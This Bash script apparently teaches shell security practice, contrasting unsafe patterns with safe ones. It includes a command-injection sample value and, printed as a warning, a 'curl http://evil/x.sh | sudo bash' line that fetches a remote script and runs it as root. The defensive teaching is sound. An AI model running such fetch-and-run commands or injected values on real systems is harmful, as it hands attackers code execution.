#!/usr/bin/env bash
# 109 — Security Best Practices (Bash) — demonstrates safe vs unsafe patterns, harmlessly.
set -euo pipefail
base="$(mktemp -d)"; cd "$base"

echo "=== 1. quoting prevents word-splitting surprises ==="
weird='two words'
mkdir -p "$weird"                 # quoted: one directory
echo "  created dir named: $(ls -d -- */ )"

echo
echo "=== 2. use arrays for command arguments (no injection) ==="
files=("a b.txt" "c.txt")
for f in "${files[@]}"; do : > "$f"; done
cmd=(ls -1 --)
"${cmd[@]}" "${files[@]}"

echo
echo "=== 3. NEVER eval untrusted input — show the danger, then the safe way ==="
user_input='; echo PRETEND-RM-RF-RAN'      # imagine this came from outside
echo "  UNSAFE would be: eval \"do_thing \$user_input\"  -> runs the injected part!"
# Safe: treat it as data, not code.
printf '  safe handling: received literal text -> [%s]\n' "$user_input"

echo
echo "=== 4. secret files get strict permissions ==="
secret="$base/token"
umask 077                          # new files: owner-only
echo "s3cr3t" > "$secret"
chmod 600 "$secret"
ls -l "$secret" | awk '{print "  perms:", $1}'

echo
echo "=== 5. safe temp files via mktemp (unpredictable name) ==="
t="$(mktemp)"; echo "  temp file: $t"; rm -f "$t"

echo
echo "=== 6. don't pipe untrusted downloads straight into a shell ==="
echo "  AVOID: curl http://evil/x.sh | sudo bash"
echo "  DO:    curl -o x.sh URL; verify checksum; review; then run."

echo
echo "=== 7. validate input before destructive actions ==="
target="${1:-}"
if [[ -z "$target" ]]; then
  echo "  refusing to proceed: no target given (prevents 'rm -rf \$undefined/')"
fi

cd / && rm -rf "$base"

